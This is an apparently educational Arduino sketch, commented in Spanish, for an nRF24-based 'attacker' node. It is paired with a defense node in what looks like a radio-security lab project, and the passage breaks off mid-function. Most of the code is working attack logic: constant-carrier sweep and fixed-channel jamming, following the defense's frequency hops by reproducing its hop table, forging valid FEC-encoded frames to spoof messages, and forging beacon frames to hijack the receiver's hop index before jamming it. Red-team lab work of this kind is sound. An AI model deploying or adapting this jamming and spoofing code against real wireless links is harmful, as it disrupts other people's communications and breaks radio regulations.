// Atacante ARES: tres modos - 1 portadora (barrido 0-76), 2 conejo (inyeccion),
// 3 canales especificos (cicla la lista CANALES mostrando el canal en el display).
// Al arrancar manda la palanca del GPIO 14 (cerrada = portadora, abierta =
// conejo); despues se cambia con el boton B1 (GPIO15) o por serial (1/2/3).
// Cableado del nRF24: SCK=12 MISO=13 MOSI=21 CSN=40 CE=39, VCC a 3V3 con
// 20 uF + 100 nF junto al modulo. Sin modulo conectado el sketch arranca
// igual y lo avisa por el puerto.

#include <Arduino.h>
#define RF24_SPI_SPEED 1000000   // cables largos: 1 MHz en vez de 10
#include <RF24.h>
#include <SPI.h>

static const uint8_t PIN_CE = 39, PIN_CSN = 40, PIN_MODO = 14;
static const uint8_t PIN_B1 = 15;

RF24 radio(PIN_CE, PIN_CSN);
static const byte PIPE[6] = "NODO1";     // direccion de la defensa (trx_node DIRECCION)
// Canales elegibles desde la GUI/serial: 'L5,15,76\n' fija la lista del
// modo 3 y 'C76\n' fija el canal del modo 4 (bloqueo). Defecto: 76.
static uint8_t canalesEsp[16] = {5, 15, 25, 35, 45, 55, 65, 75, 76};
static uint8_t nCanalesEsp = 9;
static uint8_t canalBloqueo = 76;
static char textoSuplant[12] = "conejo";  // payload de la suplantacion (GUI/serial 'T<texto>')
static uint8_t textoSuplantLen = 6;
static uint8_t ataqueCanalActual = 255;  // canal TX actual en modos 2 y 7 (para el espectro)
static uint8_t atkBits[16] = {0};         // canales atacados en la pasada en curso (para [SPEC])
static inline void marcar_atk(uint8_t ch) {
  if (ch != 255) atkBits[ch / 8] |= (uint8_t)(0x80 >> (ch % 8));
}
static uint8_t persigueCanal = 255;      // canal actual del modo 5 (busqueda o persecucion)
static int16_t detFrameChannel = -1;     // ultimo canal con trama valida oida por el detector (-1 = ninguno)
static uint8_t detCanalEscucha = 1;      // canal de la rebanada de escucha en curso
// Rango del detector (GUI/serial 'D<min>,<max>\n'): defecto 1..76.
static uint8_t detMin = 1, detMax = 76;
static uint8_t atkMin = 1, atkMax = 76;  // rango de ataque: solo el barrido (1); la portadora de persecucion se limita al rango de deteccion
static uint8_t detPerm[125];          // permutacion del rango, sin repetir
static uint8_t detPermIdx = 125;     // fuerza la primera mezcla
static uint32_t detRngState = 0;
// Busqueda de persecucion con ventana adaptativa: amplia (detMin..detMax)
// -> al ver energia se estrecha +-4 al canal -> sin decodificar en 6 s vuelve amplia
static uint8_t busqMin = 1, busqMax = 76, busqPerm[125];
static uint16_t busqIdx = 0;
static bool busqEstrecha = false;
static unsigned long busqDesde = 0;
static void busqGenerar() {
  uint8_t n = busqMax - busqMin + 1;
  for (uint8_t i = 0; i < n; i++) busqPerm[i] = busqMin + i;
  for (int i = (int)n - 1; i > 0; i--) {
    detRngState ^= detRngState << 13;
    detRngState ^= detRngState >> 17;
    detRngState ^= detRngState << 5;
    uint8_t j = detRngState % (i + 1);
    uint8_t t = busqPerm[i];
    busqPerm[i] = busqPerm[j];
    busqPerm[j] = t;
  }
  busqIdx = 0;
}

// Trama 'M' v2 de la defensa (communication-node/trx_node/trx_node.ino +
// fec.h): el conejo ahora se forja como una trama valida que el receptor
// acepta y entrega como mensaje. Radio: canal 76 inicial a 250 kbps.
static const uint8_t FRAME_SIZE = 27, PROTOCOL_VERSION = 2, SYNC_ID = 0x42;
static const uint8_t FEC_IN = 12, FEC_OUT = 21;
static const uint8_t HAMMING[16] = {
    0b0000000, 0b1101001, 0b0101010, 0b1000011,
    0b1001100, 0b0100101, 0b1100110, 0b0001111,
    0b1110000, 0b0011001, 0b1011010, 0b0110011,
    0b0111100, 0b1010101, 0b0010110, 0b1111111};
static uint8_t crc8(const uint8_t *data, int len) {
  uint8_t crc = 0;
  for (int i = 0; i < len; i++) {
    crc ^= data[i];
    for (int bit = 0; bit < 8; bit++)
      crc = (crc & 0x80) ? (uint8_t)((crc << 1) ^ 0x07) : (uint8_t)(crc << 1);
  }
  return crc;
}
static void fec_encode(const uint8_t *in, int in_len, uint8_t *out) {
  int bits_pending = 0;
  uint8_t accumulator = 0;
  int out_pos = 0;
  for (int i = 0; i < in_len; i++) {
    uint8_t nibbles[2] = {(uint8_t)(in[i] >> 4), (uint8_t)(in[i] & 0x0F)};
    for (int n = 0; n < 2; n++) {
      uint8_t code = HAMMING[nibbles[n]];
      for (int b = 6; b >= 0; b--) {
        accumulator = (uint8_t)((accumulator << 1) | ((code >> b) & 1));
        if (++bits_pending == 8) {
          out[out_pos++] = accumulator;
          bits_pending = 0;
          accumulator = 0;
        }
      }
    }
  }
  if (bits_pending > 0) out[out_pos] = (uint8_t)(accumulator << (8 - bits_pending));
}

// Inverso de fec_encode: solo para leer (detectar) lo que manda la defensa.
typedef struct {
  uint8_t data;
  uint8_t corrected;
} hamming_result_t;
static hamming_result_t hamming_decode_nibble(uint8_t code) {
  uint8_t c1 = (code >> 6) & 1, c2 = (code >> 5) & 1, c3 = (code >> 4) & 1;
  uint8_t c4 = (code >> 3) & 1, c5 = (code >> 2) & 1, c6 = (code >> 1) & 1;
  uint8_t c7 = code & 1;
  uint8_t s1 = c1 ^ c3 ^ c5 ^ c7, s2 = c2 ^ c3 ^ c6 ^ c7, s3 = c4 ^ c5 ^ c6 ^ c7;
  uint8_t pos = s1 | (s2 << 1) | (s3 << 2);
  hamming_result_t r;
  r.corrected = pos != 0 ? 1 : 0;
  if (r.corrected) {
    code ^= (uint8_t)(1 << (7 - pos));
    c3 = (code >> 4) & 1;
    c5 = (code >> 2) & 1;
    c6 = (code >> 1) & 1;
    c7 = code & 1;
  }
  r.data = (uint8_t)((c3 << 3) | (c5 << 2) | (c6 << 1) | c7);
  return r;
}
static int fec_decode(const uint8_t *in, int in_len, uint8_t *out, uint32_t *corrected_bits) {
  if (in_len % 7 != 0) return -1;
  int out_pos = 0, nibble_bits = 0;
  uint8_t nibble = 0;
  uint32_t fixed = 0;
  for (int cw = 0; cw < in_len * 8 / 7; cw++) {
    uint8_t code = 0;
    for (int b = 0; b < 7; b++) {
      int index = cw * 7 + b;
      code = (uint8_t)((code << 1) | ((in[index / 8] >> (7 - index % 8)) & 1));
    }
    hamming_result_t r = hamming_decode_nibble(code);
    fixed += r.corrected;
    nibble = (uint8_t)((nibble << 4) | r.data);
    if (++nibble_bits == 2) {
      out[out_pos++] = nibble;
      nibble_bits = 0;
    }
  }
  if (corrected_bits) *corrected_bits = fixed;
  return out_pos;
}


// Misma tabla de salto que la defensa: LFSR Galois 16 bits (mask 0xB400),
// semilla 1, M=20 canales distintos de 0..124, un paso cada 250 ms.
static uint8_t hop_table[125];
static uint8_t hop_count = 0;
static void build_hop_table() {
  uint16_t state = 1;
  bool seen[125] = {};
  while (hop_count < 20) {
    state = (state >> 1) ^ ((state & 1) ? 0xB400 : 0);
    uint8_t channel = state % 125;
    if (!seen[channel]) {
      seen[channel] = true;
      hop_table[hop_count++] = channel;
    }
  }
}

static uint8_t canalActual = 255;
enum Modo { M_PORTADORA, M_CONEJO, M_CANALES, M_BLOQUEO, M_APAGADO, M_PERSIGUE, M_DIBUJO, M_SECUESTRO };
static Modo modo = M_CONEJO;
static bool estabaPortadora = false, b1Previo = false, bloqIniciado = false,
            persigIniciado = false, secuesIniciado = false;

// Dos displays 5161BS (anodo comun), cada uno con VCC fijo a 3V3 y sus
// propios pines de segmento (resistencia de 100 ohmios por segmento):
// izquierdo en GPIO 4-11 (decenas), derecho en GPIO 1,2,3,41,42,47,16,17
// (unidades). Sin multiplexado: cada display muestra su digito fijo.
// P/C/E: ambos muestran la misma letra.
static const uint8_t SEG_PINES[8] = {4, 5, 6, 7, 8, 9, 10, 11};
static const uint8_t SEG_PINES2[8] = {1, 2, 3, 41, 42, 47, 16, 17};
static const uint8_t DIGITOS[10] = {0b11111100, 0b01100000, 0b11011010, 0b11110010,
                                    0b01100110, 0b10110110, 0b10111110, 0b11100000,
                                    0b11111110, 0b11110110};
static void aplicar_patron(const uint8_t *pines, uint8_t bits) {
  for (uint8_t i = 0; i < 8; i++) {
    bool on = (bits >> (7 - i)) & 1;
    digitalWrite(pines[i], on ? LOW : HIGH);
  }
}
static void display_bits(uint8_t bits) {
  aplicar_patron(SEG_PINES, bits);
  aplicar_patron(SEG_PINES2, bits);
}
// Canal en los dos displays (0-99: los canales van de 0 a 124 y solo
// caben 2 digitos, se muestra el resto modulo 100).
static void mostrar_canal(uint8_t c) {
  uint8_t v = c % 100;  // dos displays: solo se ve 0-99
  aplicar_patron(SEG_PINES, DIGITOS[v / 10]);
  aplicar_patron(SEG_PINES2, DIGITOS[v % 10]);
}
static void display_init() {
  for (uint8_t pin : SEG_PINES) {
    pinMode(pin, OUTPUT);
    digitalWrite(pin, HIGH);
  }
  for (uint8_t pin : SEG_PINES2) {
    pinMode(pin, OUTPUT);
    digitalWrite(pin, HIGH);
  }
}

static void portadora() {
  // Barrido por reloj: solo reconfigura al cambiar de canal, para no
  // encadenar startConstCarrier cada 2 ms
  uint8_t canal = atkMin + (millis() / 2) % (atkMax - atkMin + 1);  // barrido dentro del rango de ataque
  if (canal == canalActual) return;
  canalActual = canal;
  marcar_atk(canal);
  Serial.printf("barrido en canal %u\n", canal);
  display_bits(0b00111110);  // b = barrido (c d e f g)
  radio.startConstCarrier(RF24_PA_MAX, canal);
}

static void canales_especificos() {
  // Multi: portadora fija 150 ms en cada canal de la LISTA elegida en la
  // GUI (comando 'L...', defecto 5,15,...,76), alternando en orden y
  // volviendo a empezar. El rango del slider es del detector y del barrido.
  static unsigned long ultimoPaso = 0;
  static uint8_t idx = 0, canal = canalesEsp[0];
  unsigned long ahora = millis();
  if (ahora - ultimoPaso >= 150) {
    ultimoPaso = ahora;
    canal = canalesEsp[idx % nCanalesEsp];
    idx = (idx + 1) % nCanalesEsp;  // sin esto, idx (uint8) al pasar 255 salta indices de la lista
    canalActual = canal;
    marcar_atk(canal);
    Serial.printf("canal especifico %u\n", canal);
    radio.startConstCarrier(RF24_PA_MAX, canal);
  }
  mostrar_canal(canalActual == 255 ? canal : canalActual);
}

// Detector intercalado compartido por los modos de ataque (1,2,3,4,5,7):
// rebanadas de 3 ms de escucha cada 6 ms, canales 1..76 en orden aleatorio
// (permutacion sin repetir, nueva mezcla por pasada). Devuelve true si
// este ciclo es escucha (el modo no ataca).
// Solo informa ([DETECT]): nunca cambia el canal de ataque del modo.
// Sin powerDown/powerUp entre rebanadas (costaria ~5 ms): sale de la
// portadora con CE + registro por SPI directo, y stopListening deja la
// radio en TX, lista para writeFast/startConstCarrier al volver.
static bool detEscuchando = false, detRecienSalido = false;
static bool detPrioridad = false;  // busqueda de persecucion: escuchar continuo, sin rebanadas de ataque
static bool detContinua = false;   // modo 0 (parado): escaneo continuo por todo el rango, sin portadora
static bool detector_rebanada() {
  static uint8_t canalEscucha = 1, ultimoReportado = 255;
  static bool configurado = false;
  static uint8_t specBits[16] = {0}, detBits[16] = {0};  // bits por canal absoluto 0..124: RPD, trama valida (16 B = 128 bits)
  static uint8_t prevSpecBits[16] = {0};  // RPD de la pasada anterior: ahi se dwell largo al volver
  static bool specListo = false;
  static unsigned long ultimoPasoDet = 0;
  static uint8_t busqCada = 0;  // cada 10 pasos de busqueda se intercala el 76 (rendezvous/fijo de la defensa)
  static uint16_t busqIdx = 0, pasosDesdeEmit = 0;
  static unsigned long ultimoScanPrint = 0;
  uint8_t nPerm = detMax - detMin + 1;
  auto nuevaPasada = [&]() {  // emite la fila SPEC de la pasada que cierra y remezcla el rango
    if (specListo) {
      Serial.print("[SPEC] row=");
      for (uint8_t b = 0; b < 16; b++) Serial.printf("%02X", specBits[b]);
      Serial.print(" atk=");
      for (uint8_t b = 0; b < 16; b++) Serial.printf("%02X", atkBits[b]);
      Serial.print(" det=");
      for (uint8_t b = 0; b < 16; b++) Serial.printf("%02X", detBits[b]);
      Serial.printf(" rng=%u-%u\n", detMin, detMax);
          memcpy(prevSpecBits, specBits, sizeof(specBits));
          memset(specBits, 0, sizeof(specBits));
          memset(atkBits, 0, sizeof(atkBits));
      memset(detBits, 0, sizeof(detBits));
    }
    specListo = true;
    if (!detRngState) detRngState = millis() ^ 0x9E3779B9UL ^ (uint32_t)analogRead(0);
    for (uint8_t i = 0; i < nPerm; i++) detPerm[i] = detMin + i;
    for (int i = (int)nPerm - 1; i > 0; i--) {
      detRngState ^= detRngState << 13;
      detRngState ^= detRngState >> 17;
      detRngState ^= detRngState << 5;
      uint8_t j = detRngState % (i + 1);
      uint8_t t = detPerm[i];
      detPerm[i] = detPerm[j];
      detPerm[j] = t;
    }
    detPermIdx = 0;
  };
  // Canal de ataque actual (estado real de emision): se acumula en cada
  // llamada para que la pasada marque TODOS los canales atacados, no solo
  // el de este instante (en barrido la fila queda completa).
  uint8_t atkNow = 255;
  if (modo == M_BLOQUEO) atkNow = canalBloqueo;
  else if (modo == M_PORTADORA || modo == M_CANALES) atkNow = canalActual;
  else if (modo == M_CONEJO || modo == M_SECUESTRO) atkNow = ataqueCanalActual; // TX bursts: suplantacion salta por su tabla; secuestro barre balizas y luego fija el 80
  else if (modo == M_PERSIGUE) atkNow = persigueCanal;
  marcar_atk(atkNow);
  if (detPrioridad || detContinua || (millis() % 6) < 3) {
    if (!detEscuchando) {
      detEscuchando = true;
      ultimoReportado = 255;
      if (detPermIdx >= nPerm) nuevaPasada();
      canalEscucha = detPerm[detPermIdx++];
      detCanalEscucha = canalEscucha;
      radio.ce(LOW);
      SPI.beginTransaction(SPISettings(1000000, MSBFIRST, SPI_MODE0));
      digitalWrite(PIN_CSN, LOW);
      SPI.transfer(0x06);
      uint8_t rfSetup = SPI.transfer(0xFF);
      digitalWrite(PIN_CSN, HIGH);
      digitalWrite(PIN_CSN, LOW);
      SPI.transfer(0x26);
      SPI.transfer(rfSetup & ~0x90);
      digitalWrite(PIN_CSN, HIGH);
      SPI.endTransaction();
      if (!configurado) {
        configurado = true;
        radio.setCRCLength(RF24_CRC_16);
        radio.setAutoAck(false);
        radio.openReadingPipe(1, PIPE);
      }
      radio.flush_rx();
      radio.setChannel(canalEscucha);
      radio.startListening();
      delayMicroseconds(800);  // asentar el RX antes de muestrear el RPD
      bool rpd = radio.testCarrier();
      if (rpd) {
        uint8_t bit = canalEscucha;  // bit por canal absoluto 0..124
        specBits[bit / 8] |= (uint8_t)(0x80 >> (bit % 8));
      }
      if (millis() - ultimoScanPrint >= 25) {  // palito de la GUI alineado con esta muestra
        ultimoScanPrint = millis();
        Serial.printf("[SCAN] %u %u\n", canalEscucha, rpd ? 1 : 0);
      }
    }
    if (radio.available()) {
      uint8_t frame[FRAME_SIZE];
      radio.read(frame, FRAME_SIZE);
      if (frame[0] == PROTOCOL_VERSION && frame[2] == SYNC_ID && canalEscucha != ultimoReportado) {
        ultimoReportado = canalEscucha;
        detFrameChannel = canalEscucha;  // para que perseguir() pueda sincronizar con esto
        detBits[canalEscucha / 8] |= (uint8_t)(0x80 >> (canalEscucha % 8));  // comunicacion valida en este canal
        Serial.printf("[DETECT] canal %u tipo %c seq %u\n", canalEscucha, frame[3], frame[1]);
        if (frame[3] == 'M' && frame[4] == FEC_OUT) {
          uint8_t dec[FEC_IN];
          uint32_t fixed = 0;
          if (fec_decode(&frame[5], FEC_OUT, dec, &fixed) >= 0 && dec[0] <= 11) {
            char txt[12] = {0};
            memcpy(txt, &dec[1], dec[0]);
            Serial.printf("[DETECT] texto: %s\n", txt);
          }
        }
      }
    }
    if ((detPrioridad || detContinua) && millis() - ultimoPasoDet >= (detPrioridad ? (busqEstrecha ? 12 : ((canalEscucha == 76 || (prevSpecBits[canalEscucha / 8] >> (7 - (canalEscucha % 8)) & 1)) ? 15 : 3)) : 3)) {  // continua: 3 ms/canal; busqueda amplia: 3 ms (15 en 76/con energia); estrecha: 12 ms
      ultimoPasoDet = millis();
      ultimoReportado = 255;  // en cada canal nuevo se puede volver a reportar deteccion
      if (detPrioridad) {
        if (++pasosDesdeEmit >= (busqMax - busqMin + 1)) { nuevaPasada(); pasosDesdeEmit = 0; }
        canalEscucha = (!busqEstrecha && busqCada++ % 10 == 9 && detMin <= 76 && 76 <= detMax) ? 76 : busqPerm[(busqIdx++) % (busqMax - busqMin + 1)];
      } else {
        if (detPermIdx >= nPerm) nuevaPasada();
        canalEscucha = detPerm[detPermIdx++];
      }
      detCanalEscucha = canalEscucha;
      radio.ce(LOW);  // cambiar de canal con CE alto no reengancha el PLL: RPD/frames quedaban en cero
      radio.flush_rx();
      radio.setChannel(canalEscucha);
      radio.startListening();
      delayMicroseconds(800);
      bool rpd = radio.testCarrier();
      if (rpd) {
        uint8_t bit = canalEscucha;
        specBits[bit / 8] |= (uint8_t)(0x80 >> (bit % 8));
        if (detPrioridad && !busqEstrecha) {  // energia en este canal: estrechar la busqueda ahi
          busqEstrecha = true;
          busqDesde = millis();
          int16_t mn = (int16_t)canalEscucha - 4, mx = (int16_t)canalEscucha + 4;
          busqMin = (uint8_t)(mn < detMin ? detMin : mn);
          busqMax = (uint8_t)(mx > detMax ? detMax : mx);
          busqGenerar();
        }
      }
      if (millis() - ultimoScanPrint >= 25) {
        ultimoScanPrint = millis();
        Serial.printf("[SCAN] %u %u\n", canalEscucha, rpd ? 1 : 0);
      }
    }
    return true;
  }
  if (detEscuchando) {
    detEscuchando = false;
    detRecienSalido = true;
    radio.stopListening();
    radio.flush_rx();
  }
  return false;
}

// Modo 4: portadora fija en canalBloqueo (defecto 76, elegible por serial
// 'C<n>') + detector pasivo intercalado: rebanadas de 3 ms de escucha cada
// 6 ms saltando de canal en canal (1..76 secuencial, uno por rebanada) y reporta por
// serial en que canal oye tramas validas ([DETECT]). Parece simultaneo
// con el bloqueo sin serlo: la portadora se pausa en cada rebanada.
// Solo informa: jamas cambia canalBloqueo. El display muestra el bloqueado.
static void bloqueo_escucha() {
  static unsigned long ultimoRefuerzo = 0;
  if (!bloqIniciado) {
    bloqIniciado = true;
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.openReadingPipe(1, PIPE);
    radio.stopListening();
    estabaPortadora = true;  // al salir a conejo hay que rearmar (CW->TX)
    Serial.printf("[BLOQUEO] portadora fija en canal %u (+detector intercalado)\n", canalBloqueo);
    radio.startConstCarrier(RF24_PA_MAX, canalBloqueo);
    ultimoRefuerzo = millis();
  }
  if (detector_rebanada()) {
    // rebanada de escucha: la portadora queda en pausa este ciclo
  } else {
    if (detRecienSalido) {
      detRecienSalido = false;
      radio.startConstCarrier(RF24_PA_MAX, canalBloqueo);
      ultimoRefuerzo = millis();
    }
    if (millis() - ultimoRefuerzo >= 5000) {
      ultimoRefuerzo = millis();
      radio.startConstCarrier(RF24_PA_MAX, canalBloqueo);
    }
  }
  uint8_t v = canalBloqueo % 100;  // dos displays: el canal que bloquea (0-99)
  aplicar_patron(SEG_PINES, DIGITOS[v / 10]);
  aplicar_patron(SEG_PINES2, DIGITOS[v % 10] | ((millis() / 500) & 1));
}

// Modo 5: persigue el salto. Escucha en toda su secuencia hasta oir una trama
// valida, calcula la fase de su salto y pone portadora en el canal que la
// defensa usa en cada turno (250 ms).
static void perseguir() {
  static bool sincronizado = false, fijo = false;
  static uint8_t canalP = 255, canalFijo = 76;
  static unsigned long ancla = 0;
  static int16_t candidatoIdx = -1, candidatoFijo = -1;
  static uint8_t candidatoHits = 0, candidatoFijoHits = 0, hitsTotales = 0;
  static unsigned long anclaPendiente = 0;
  if (!persigIniciado) {
    persigIniciado = true;
    sincronizado = false;
    fijo = false;
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.openReadingPipe(1, PIPE);
    estabaPortadora = true;  // al salir a conejo hay que rearmar (escucha->TX)
    persigueCanal = 255;  // sin sincronizar no hay ataque: atkBits en cero
    detPrioridad = true;  // buscando: escuchar continuo, sin rebanadas de ataque
    busqEstrecha = false;
    busqMin = detMin;
    busqMax = detMax;
    busqGenerar();
    candidatoIdx = candidatoFijo = -1;
    candidatoHits = candidatoFijoHits = hitsTotales = 0;
    Serial.println("[PERSIGUE] escuchando para sincronizar");
  }
  if (!sincronizado) {
    if (busqEstrecha && millis() - busqDesde > 6000) {  // sin decodificar en la ventana estrecha: reampliar
      busqEstrecha = false;
      busqMin = detMin;
      busqMax = detMax;
      busqGenerar();
      Serial.println("[PERSIGUE] sin deteccion: vuelve a rango amplio");
    }
    // Busqueda: escucha continua por el detector (prioridad de deteccion).
    // No hay portadora todavia: persigueCanal queda en 255 y atkBits en cero
    // hasta confirmar sincronia con 2 tramas coherentes (ruido solo no
    // decodifica: el detector exige version+SYNC_ID+CRC de la defensa).
    detector_rebanada();
    if (detFrameChannel >= 0) {
      uint8_t ch = (uint8_t)detFrameChannel;
      detFrameChannel = -1;
      int encontrada = -1;
      for (uint8_t i = 0; i < hop_count; i++) {
        if (hop_table[i] == ch) encontrada = i;
      }
      if (encontrada >= 0) {
        // 2 tramas validas de su tabla (de cualquier canal) confirman: el
        // ruido no decodifica, asi que no hay falso positivo posible. La
        // fase sale de la ultima trama (error <= su dwell de 250 ms).
        anclaPendiente = millis() - (unsigned long)encontrada * 250UL;
        candidatoFijo = -1; candidatoFijoHits = 0;
        if (++hitsTotales >= 2) {
          sincronizado = true;
          fijo = false;
          detPrioridad = false;
          busqEstrecha = false;
          canalP = 255;
          persigueCanal = ch;
          ancla = anclaPendiente;
          Serial.printf("[PERSIGUE] sincronizado en canal %u\n", ch);
        }
      } else {
        hitsTotales = 0;
        if ((int16_t)ch == candidatoFijo) candidatoFijoHits++; else { candidatoFijo = ch; candidatoFijoHits = 1; }
        candidatoIdx = -1; candidatoHits = 0;
        if (candidatoFijoHits >= 2) {
          sincronizado = true;
          fijo = true;  // canal fuera de su tabla (p. ej. fijo 76): se fija ahi
          detPrioridad = false;
          busqEstrecha = false;
          canalP = 255;
          canalFijo = ch;
          persigueCanal = ch;
          Serial.printf("[PERSIGUE] fijo en canal %u (fuera de su tabla)\n", ch);
        }
      }
    }
    display_bits(0b10011110);  // E = escuchando (buscar no es atacar: sin portadora todavia)
    return;
  }
  if (detFrameChannel >= 0 && !fijo) {  // refina la fase con cada trama oida ya sincronizado
    uint8_t ch = (uint8_t)detFrameChannel;
    detFrameChannel = -1;
    for (uint8_t i = 0; i < hop_count; i++) {
      if (hop_table[i] == ch) {
        long med = (long)millis() - (long)i * 250L - (long)ancla;
        long d = ((med % 5000) + 7500) % 5000 - 2500;
        ancla += (unsigned long)(d / 2);
        break;
      }
    }
  } else {
    detFrameChannel = -1;
  }
  if (detector_rebanada()) {  // ya sincronizado: intercalar deteccion con la persecucion
    mostrar_canal(persigueCanal);
    return;
  }
  if (detRecienSalido) { detRecienSalido = false; canalP = 255; }
  uint8_t canalSig = fijo ? canalFijo : hop_table[((millis() - ancla) / 250) % hop_count];
  if (canalSig < detMin || canalSig > detMax) {  // fuera del rango de deteccion: este turno no se ataca
    if (canalP != 255) { radio.stopConstCarrier(); radio.powerUp(); canalP = 255; }
    persigueCanal = 255;
  } else {
    persigueCanal = canalSig;
    if (canalSig != canalP) {
      canalP = canalSig;
      radio.startConstCarrier(RF24_PA_MAX, canalSig);
    }
  }
  mostrar_canal(canalSig);
}

// Modo 6: dibuja la foto del conejo en el espectro, pixel a pixel: cada
// columna es un canal (0..99) y cada fila un instante; portadora en el
// canal del pixel = punto marcado en la cascada de un SDR/analizador.
// Retuniza en cada pixel encendido (si no, la racha quedaria en un solo
// canal). El patron se verifica imprimiendolo en ASCII por el puerto.
#include "conejo_img.h"  // CONEJO_IMG[60]: 60 filas de 100 chars ('#'/'.')
static void dibujar_conejo() {
  const uint8_t canalBase = 0, pixelMs = 8;
  bool encendido = false;
  for (uint8_t fila = 0; fila < 60; fila++) {
    for (uint8_t col = 0; col < 100; col++) {
      bool on = CONEJO_IMG[fila][col] == '#';
      if (on) {
        radio.startConstCarrier(RF24_PA_MAX, canalBase + col);
        encendido = true;
      } else if (encendido) {
        radio.stopConstCarrier();
        encendido = false;
      }
      delay(pixelMs);
    }
    if (encendido) {
      radio.stopConstCarrier();
      encendido = false;
    }
  }
}

// Modo 7: secuestro de baliza. Forja tramas 'S' (baliza de borde) con un
// indice fijo: su receptor adopta ese hop_index y corrige la fase contra
// nosotros (trx_node.ino, receive_fhss). Luego ponemos portadora en ese
// canal. Ciclo: 2 s de balizas falsas + 4 s de bloqueo.
static void secuestro() {
  static unsigned long inicio = 0, ultimaBaliza = 0, ultimoRefuerzo = 0;
  static bool enPortadora = false;
  const uint8_t objetivo = 0;              // indice en la tabla de la defensa
  uint8_t canalObj = hop_table[objetivo];   // semilla 1, M 20 -> canal 80
  if (!secuesIniciado) {
    secuesIniciado = true;
    inicio = millis();
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.stopListening();
    enPortadora = false;
    Serial.printf("[SECUESTRO] forzando su indice %u (canal %u)\n", objetivo, canalObj);
  }
  if (detector_rebanada()) { mostrar_canal(canalObj); return; }
  if (detRecienSalido) {
    detRecienSalido = false;
    if (enPortadora) { enPortadora = false; ultimoRefuerzo = 0; }  // fuerza reponer la portadora
  }
  bool faseBalizas = (millis() - inicio) % 6000 < 2000;
  if (faseBalizas) {
    if (enPortadora) {           // salir de la portadora para poder transmitir
      radio.stopConstCarrier();
      radio.powerUp();
      radio.stopListening();
      enPortadora = false;
    }
    // barre su tabla completa: la baliza falsa se manda en cada canal, asi
    // la oyen sin importar en cual esten
    static uint8_t barrido = 0;
    if (millis() - ultimaBaliza >= 20) {
      ultimaBaliza = millis();
      barrido = (barrido + 1) % hop_count;
      radio.stopListening();
      radio.setChannel(hop_table[barrido]);
      ataqueCanalActual = hop_table[barrido];
      uint8_t frame[FRAME_SIZE] = {0};
      frame[0] = PROTOCOL_VERSION;
      frame[1] = objetivo;       // indice que su receptor adopta
      frame[2] = SYNC_ID;
      frame[3] = 'S';
      frame[4] = 0;              // baliza de borde: re-adopta indice y fase
      radio.writeFast(frame, FRAME_SIZE);
      (void)radio.txStandBy(20);
    }
  } else if (millis() - ultimoRefuerzo >= 250) {
    ultimoRefuerzo = millis();
    radio.startConstCarrier(RF24_PA_MAX, canalObj);
    ataqueCanalActual = canalObj;
    enPortadora = true;
  }
  mostrar_canal(canalObj);
}
static void fijar_modo(Modo m) {
  if (m == modo) return;
  modo = m;
  canalActual = 255;
  if (m == M_BLOQUEO) bloqIniciado = false;
  if (m == M_PERSIGUE) persigIniciado = false;
  else detPrioridad = false;  // al salir de persecucion se apaga la busqueda continua
  if (m != M_APAGADO) detContinua = false;  // al salir de solo-escucha vuelve el intercalado normal
  if (m == M_SECUESTRO) secuesIniciado = false;
  Serial.printf("MODO %s\n", m == M_PORTADORA ? "barrido" : m == M_CONEJO ? "suplantacion" : m == M_CANALES ? "multi" : m == M_BLOQUEO ? "bloqueo fijo 76" : m == M_PERSIGUE ? "persiguiendo su salto" : m == M_DIBUJO ? "dibujando el conejo" : m == M_SECUESTRO ? "secuestro de baliza" : "solo escucha");
}

static void aplicar_config(char tipo, const String& buf) {
  if (tipo == 'C') {  // C<n>\n : canal de bloqueo del modo 4
    canalBloqueo = (uint8_t)constrain(buf.toInt(), 0, 124);
    Serial.printf("[CONFIG] canal bloqueo = %u\n", canalBloqueo);
    if (modo == M_BLOQUEO) bloqIniciado = false;  // reaplica al instante
    return;
  }
  if (tipo == 'T') {  // T<texto>\n : mensaje de la suplantacion (max 11 chars impresos)
    uint8_t n = (uint8_t)min((int)buf.length(), 11);
    if (n == 0) return;
    memcpy(textoSuplant, buf.c_str(), n);
    textoSuplant[n] = '\0';
    textoSuplantLen = n;
    Serial.printf("[CONFIG] mensaje suplantacion = %s\n", textoSuplant);
    return;
  }
  if (tipo == 'D') {  // D<min>,<max>\n : rango del detector (0..124)
    int coma = buf.indexOf(',');
    if (coma < 0) return;
    uint8_t mn = (uint8_t)constrain(buf.substring(0, coma).toInt(), 0, 124);
    uint8_t mx = (uint8_t)constrain(buf.substring(coma + 1).toInt(), 0, 124);
    if (mx < mn) { uint8_t t = mn; mn = mx; mx = t; }
    detMin = mn;
    detMax = mx;
    detPermIdx = 125;  // fuerza remezclar con el rango nuevo en la proxima rebanada
    Serial.printf("[CONFIG] rango detector = %u-%u\n", detMin, detMax);
    return;
  }
  if (tipo == 'A') {  // A<min>,<max>\n : rango de ataque (barrido y persecucion)
    int coma = buf.indexOf(',');
    if (coma < 0) return;
    uint8_t mn = (uint8_t)constrain(buf.substring(0, coma).toInt(), 0, 124);
    uint8_t mx = (uint8_t)constrain(buf.substring(coma + 1).toInt(), 0, 124);
    if (mx < mn) { uint8_t t = mn; mn = mx; mx = t; }
    atkMin = mn;
    atkMax = mx;
    Serial.printf("[CONFIG] rango ataque = %u-%u\n", atkMin, atkMax);
    return;
  }
  if (tipo == 'L') {  // L<n,n,...>\n : lista del modo 3 (max 16, 0-124)
    uint8_t tmp[16];
    uint8_t n = 0;
    int desde = 0;
    for (int i = 0; i <= (int)buf.length() && n < 16; i++) {
      if (i == (int)buf.length() || buf[i] == ',') {
        if (i > desde) tmp[n++] = (uint8_t)constrain(buf.substring(desde, i).toInt(), 0, 124);
        desde = i + 1;
      }
    }
    if (n == 0) return;
    memcpy(canalesEsp, tmp, n);
    nCanalesEsp = n;
    Serial.print("[CONFIG] canales modo 3 =");
